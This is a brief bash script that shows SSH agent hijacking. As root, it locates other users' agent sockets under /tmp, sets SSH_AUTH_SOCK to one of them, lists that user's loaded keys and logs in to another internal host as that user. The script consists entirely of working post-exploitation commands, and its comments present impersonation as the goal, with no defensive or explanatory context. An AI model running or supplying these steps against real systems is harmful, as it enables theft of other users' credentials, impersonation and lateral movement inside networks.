#!/usr/bin/env bash
# As root, find active agent sockets
find /tmp/ssh-* -type s 2>/dev/null

# Set the environment to use a user's agent
export SSH_AUTH_SOCK=/tmp/ssh-XXXXX/agent.12345

# Now you can use THEIR loaded keys
ssh-add -l   # List their keys
ssh user@other-internal-host   # Authenticate as them
